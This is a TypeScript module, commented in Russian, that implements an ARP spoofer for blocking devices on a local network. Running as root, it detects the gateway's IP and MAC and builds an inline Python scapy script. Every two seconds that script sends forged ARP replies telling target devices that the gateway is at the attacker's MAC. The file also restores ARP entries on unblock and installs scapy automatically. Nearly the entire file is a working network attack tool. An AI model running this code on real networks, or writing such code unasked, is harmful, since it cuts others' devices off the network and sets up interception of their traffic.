import { exec, execSync, ChildProcess } from 'child_process';
import { promisify } from 'util';
import { info, warn, log } from '../../utils/logger';

const execAsync = promisify(exec);

interface BlockedDevice {
  mac: string;
  ip: string;
  process?: ChildProcess;
}

/**
 * ARP Spoofer Module
 * Блокирует устройства через ARP-спуфинг
 * Работает локально на Mac/Linux
 * 
 * ВАЖНО: Требует запуска приложения с sudo:
 * sudo npx ts-node src/main-unified.ts
 */
export class ArpSpoofer {
  private blockedDevices: Map<string, BlockedDevice> = new Map();
  private gatewayIp: string = '';
  private gatewayMac: string = '';
  private interfaceName: string = '';
  private isInitialized: boolean = false;
  private spoofInterval?: NodeJS.Timeout;
  private hasSudo: boolean = false;

  /**
   * Инициализация - получаем информацию о сети
   */
  async init(): Promise<boolean> {
    try {
      // Проверяем, запущено ли с sudo
      this.hasSudo = this.checkSudo();
      if (!this.hasSudo) {
        warn('[ARP] Not running as root. Run with: sudo npx ts-node src/main-unified.ts', 'ArpSpoofer', {});
      }

      // Получаем gateway IP
      this.gatewayIp = this.getGatewayIp();
      if (!this.gatewayIp) {
        warn('[ARP] Could not detect gateway IP', 'ArpSpoofer', {});
        return false;
      }
      info(`[ARP] Gateway IP: ${this.gatewayIp}`, 'ArpSpoofer', {});

      // Получаем gateway MAC
      this.gatewayMac = this.getGatewayMac(this.gatewayIp);
      if (!this.gatewayMac) {
        warn('[ARP] Could not detect gateway MAC', 'ArpSpoofer', {});
        return false;
      }
      info(`[ARP] Gateway MAC: ${this.gatewayMac}`, 'ArpSpoofer', {});

      // Получаем имя интерфейса
      this.interfaceName = this.getDefaultInterface();
      if (!this.interfaceName) {
        warn('[ARP] Could not detect network interface', 'ArpSpoofer', {});
        return false;
      }
      info(`[ARP] Interface: ${this.interfaceName}`, 'ArpSpoofer', {});

      this.isInitialized = true;
      
      // Запускаем цикл спуфинга
      this.startSpoofLoop();
      
      return true;
    } catch (error) {
      log(error as Error, 'ArpSpoofer.init', {});
      return false;
    }
  }

  /**
   * Проверить, запущено ли с правами root
   */
  private checkSudo(): boolean {
    try {
      return process.getuid?.() === 0;
    } catch {
      return false;
    }
  }

  /**
   * Получить IP шлюза
   */
  private getGatewayIp(): string {
    try {
      if (process.platform === 'darwin') {
        // macOS
        const result = execSync('route -n get default 2>/dev/null | grep gateway | awk \'{print $2}\'', { encoding: 'utf-8' });
        return result.trim();
      } else {
        // Linux
        const result = execSync('ip route | grep default | awk \'{print $3}\' | head -1', { encoding: 'utf-8' });
        return result.trim();
      }
    } catch {
      return '';
    }
  }

  /**
   * Получить MAC шлюза
   */
  private getGatewayMac(gatewayIp: string): string {
    try {
      // Пингуем чтобы обновить ARP кэш
      execSync(`ping -c 1 -W 1 ${gatewayIp} 2>/dev/null || true`, { encoding: 'utf-8' });
      
      if (process.platform === 'darwin') {
        // macOS: arp -a выводит в формате "? (192.168.1.1) at 64:dd:68:69:a5:28 on en0"
        const result = execSync(`arp -a | grep "\\(${gatewayIp}\\)" | head -1`, { encoding: 'utf-8' });
        const match = result.match(/at\s+([0-9a-f:]+)\s+on/i);
        if (match && match[1]) {
          return match[1].toLowerCase();
        }
      } else {
        // Linux
        const result = execSync(`arp -n ${gatewayIp} 2>/dev/null | grep -v Address | head -1 | awk '{print $3}'`, { encoding: 'utf-8' });
        const mac = result.trim().split('\n')[0];
        if (mac && mac.match(/^([0-9a-f]{1,2}:){5}[0-9a-f]{1,2}$/i)) {
          return mac.toLowerCase();
        }
      }
      
      return '';
    } catch {
      return '';
    }
  }

  /**
   * Получить имя сетевого интерфейса
   */
  private getDefaultInterface(): string {
    try {
      if (process.platform === 'darwin') {
        const result = execSync('route -n get default 2>/dev/null | grep interface | awk \'{print $2}\'', { encoding: 'utf-8' });
        return result.trim();
      } else {
        const result = execSync('ip route | grep default | awk \'{print $5}\' | head -1', { encoding: 'utf-8' });
        return result.trim();
      }
    } catch {
      return 'en0'; // Default for macOS
    }
  }

  /**
   * Получить наш MAC адрес
   */
  private getOurMac(): string {
    try {
      if (process.platform === 'darwin') {
        const result = execSync(`ifconfig ${this.interfaceName} | grep ether | awk '{print $2}'`, { encoding: 'utf-8' });
        return result.trim().toLowerCase();
      } else {
        const result = execSync(`ip link show ${this.interfaceName} | grep ether | awk '{print $2}'`, { encoding: 'utf-8' });
        return result.trim().toLowerCase();
      }
    } catch {
      return '';
    }
  }

  /**
   * Блокировать устройство
   */
  async blockDevice(mac: string, ip: string): Promise<boolean> {
    if (!this.isInitialized) {
      const initialized = await this.init();
      if (!initialized) {
        throw new Error('ARP Spoofer not initialized. Check network configuration.');
      }
    }

    // Проверяем sudo права
    if (!this.hasSudo) {
      throw new Error('Requires sudo. Run: sudo npx ts-node src/main-unified.ts');
    }

    // Проверяем и устанавливаем инструменты если нужно
    const toolsOk = await this.ensureTools();
    if (!toolsOk) {
      throw new Error('No ARP tools. Run: pip3 install scapy');
    }

    const normalizedMac = mac.toLowerCase();
    
    if (this.blockedDevices.has(normalizedMac)) {
      info(`[ARP] Device ${mac} already blocked`, 'ArpSpoofer', {});
      return true;
    }

    const ourMac = this.getOurMac();
    info(`[ARP] Blocking device: ${ip} (${mac})`, 'ArpSpoofer', {});
    info(`[ARP] Our MAC: ${ourMac}, Gateway: ${this.gatewayIp} (${this.gatewayMac})`, 'ArpSpoofer', {});
    info(`[ARP] Sending fake ARP: "${this.gatewayIp} is at ${ourMac}" to ${ip}`, 'ArpSpoofer', {});
    
    // Добавляем в список заблокированных
    this.blockedDevices.set(normalizedMac, { mac: normalizedMac, ip });
    
    // Отправляем первые ARP пакеты и ждем результат
    await this.sendArpSpoofAsync(ip, normalizedMac);
    
    info(`[ARP] ✓ Device ${ip} (${mac}) is now being blocked`, 'ArpSpoofer', {});
    info(`[ARP] ARP packets will be sent every 2 seconds`, 'ArpSpoofer', {});
    return true;
  }

  /**
   * Разблокировать устройство
   */
  async unblockDevice(mac: string): Promise<boolean> {
    const normalizedMac = mac.toLowerCase();
    
    if (!this.blockedDevices.has(normalizedMac)) {
      info(`[ARP] Device ${mac} is not blocked`, 'ArpSpoofer', {});
      return true;
    }

    const device = this.blockedDevices.get(normalizedMac)!;
    
    // Удаляем из списка
    this.blockedDevices.delete(normalizedMac);
    
    // Восстанавливаем правильный ARP для устройства
    this.restoreArp(device.ip);
    
    info(`[ARP] ✓ Device ${device.ip} (${mac}) unblocked`, 'ArpSpoofer', {});
    return true;
  }

  /**
   * Отправить ARP спуф пакет (говорим устройству что мы - роутер)
   * Асинхронный метод - не блокирует event loop
   */
  private async sendArpSpoofAsync(targetIp: string, targetMac: string): Promise<void> {
    if (!this.hasSudo) {
      return;
    }

    try {
      const ourMac = this.getOurMac();
      if (!ourMac) {
        warn('[ARP] Could not get our MAC address', 'ArpSpoofer', {});
        return;
      }
      
      // Используем Python scapy - самый надежный метод
      // Отправляем ARP reply: говорим target что gateway IP (роутер) имеет НАШ MAC
      // Это заставляет target отправлять весь трафик нам вместо роутера
      const scapyScript = `
import sys
try:
    from scapy.all import ARP, Ether, sendp, conf
    conf.verb = 0
    # ARP reply: "I am the gateway"
    pkt = Ether(dst='${targetMac}')/ARP(
        op=2,
        psrc='${this.gatewayIp}',
        hwsrc='${ourMac}',
        pdst='${targetIp}',
        hwdst='${targetMac}'
    )
    sendp(pkt, iface='${this.interfaceName}', verbose=False, count=5)
    print('OK')
except Exception as e:
    print(f'ERR: {e}', file=sys.stderr)
    sys.exit(1)
`;
      
      const result = await execAsync(`python3 -c "${scapyScript.replace(/"/g, '\\"')}"`, { timeout: 10000 });
      
      if (result.stdout.includes('OK')) {
        // Успешно отправлено
        return;
      }
    } catch (error) {
      // Логируем только первую ошибку
      const errMsg = (error as Error).message;
      if (!errMsg.includes('timeout')) {
        warn(`[ARP] Spoof error: ${errMsg.substring(0, 100)}`, 'ArpSpoofer', {});
      }
    }
  }

  /**
   * Синхронная версия для первого спуфа
   */
  private sendArpSpoof(targetIp: string, targetMac: string): void {
    // Запускаем асинхронно, не ждем результата
    this.sendArpSpoofAsync(targetIp, targetMac).catch(() => {});
  }

  /**
   * Восстановить правильный ARP для устройства
   */
  private async restoreArpAsync(targetIp: string): Promise<void> {
    if (!this.hasSudo) return;

    try {
      // Метод 1: Python scapy
      try {
        const scapyCmd = `python3 -c "
from scapy.all import ARP, Ether, sendp
pkt = Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(op='is-at', psrc='${this.gatewayIp}', hwsrc='${this.gatewayMac}', pdst='${targetIp}')
sendp(pkt, iface='${this.interfaceName}', verbose=False, count=5)
" 2>/dev/null`;
        await execAsync(scapyCmd, { timeout: 5000 });
        return;
      } catch {}

      // Метод 2: arping
      try {
        await execAsync(`arping -c 3 -U -s ${this.gatewayIp} -S ${this.gatewayMac} ${targetIp} 2>/dev/null || true`, { timeout: 5000 });
      } catch {}

    } catch (error) {
      log(error as Error, 'ArpSpoofer.restoreArp', { targetIp });
    }
  }

  /**
   * Синхронная обертка
   */
  private restoreArp(targetIp: string): void {
    this.restoreArpAsync(targetIp).catch(() => {});
  }

  /**
   * Цикл отправки ARP спуф пакетов
   */
  private startSpoofLoop(): void {
    // Отправляем ARP спуф каждые 2 секунды для всех заблокированных устройств
    this.spoofInterval = setInterval(async () => {
      if (!this.hasSudo) return;
      
      for (const [mac, device] of this.blockedDevices) {
        // Не ждем завершения, просто запускаем
        this.sendArpSpoofAsync(device.ip, mac).catch(() => {});
      }
    }, 2000);
  }

  /**
   * Проверить, заблокировано ли устройство
   */
  isBlocked(mac: string): boolean {
    return this.blockedDevices.has(mac.toLowerCase());
  }

  /**
   * Получить список заблокированных устройств
   */
  getBlockedDevices(): string[] {
    return Array.from(this.blockedDevices.keys());
  }

  /**
   * Проверить доступность инструментов для ARP спуфинга
   * Только scapy поддерживается (arping не работает для спуфинга)
   */
  checkTools(): { available: boolean; tool: string; installCmd: string } {
    // Проверяем scapy - единственный надежный инструмент
    try {
      execSync('python3 -c "from scapy.all import ARP, Ether, sendp" 2>/dev/null', { encoding: 'utf-8', timeout: 10000 });
      return { available: true, tool: 'scapy', installCmd: '' };
    } catch {}

    // Ничего не найдено
    return { 
      available: false, 
      tool: 'none', 
      installCmd: 'pip3 install scapy' 
    };
  }

  /**
   * Автоматическая установка scapy
   */
  async installTools(): Promise<boolean> {
    info('[ARP] Installing scapy...', 'ArpSpoofer', {});
    
    try {
      // Пробуем установить scapy через pip3
      await execAsync('pip3 install scapy --quiet 2>/dev/null', { timeout: 60000 });
      info('[ARP] ✓ scapy installed successfully', 'ArpSpoofer', {});
      return true;
    } catch (e1) {
      // Пробуем через pip
      try {
        await execAsync('pip install scapy --quiet 2>/dev/null', { timeout: 60000 });
        info('[ARP] ✓ scapy installed successfully', 'ArpSpoofer', {});
        return true;
      } catch (e2) {
        warn('[ARP] Failed to install scapy. Install manually: pip3 install scapy', 'ArpSpoofer', {});
        return false;
      }
    }
  }

  /**
   * Проверить и установить инструменты если нужно
   */
  async ensureTools(): Promise<boolean> {
    const tools = this.checkTools();
    if (tools.available) {
      info(`[ARP] Using ${tools.tool} for ARP spoofing`, 'ArpSpoofer', {});
      return true;
    }

    // Автоматически устанавливаем
    info('[ARP] No ARP tools found, installing...', 'ArpSpoofer', {});
    const installed = await this.installTools();
    
    if (installed) {
      // Проверяем еще раз
      const check = this.checkTools();
      return check.available;
    }
    
    return false;
  }

  /**
   * Очистка - разблокировать все и остановить цикл
   */
  cleanup(): void {
    info('[ARP] Cleaning up - unblocking all devices', 'ArpSpoofer', {});
    
    // Остановить цикл
    if (this.spoofInterval) {
      clearInterval(this.spoofInterval);
    }

    // Разблокировать все устройства
    for (const [mac, device] of this.blockedDevices) {
      this.restoreArp(device.ip);
    }
    
    this.blockedDevices.clear();
  }
}

// Синглтон
export const arpSpoofer = new ArpSpoofer();
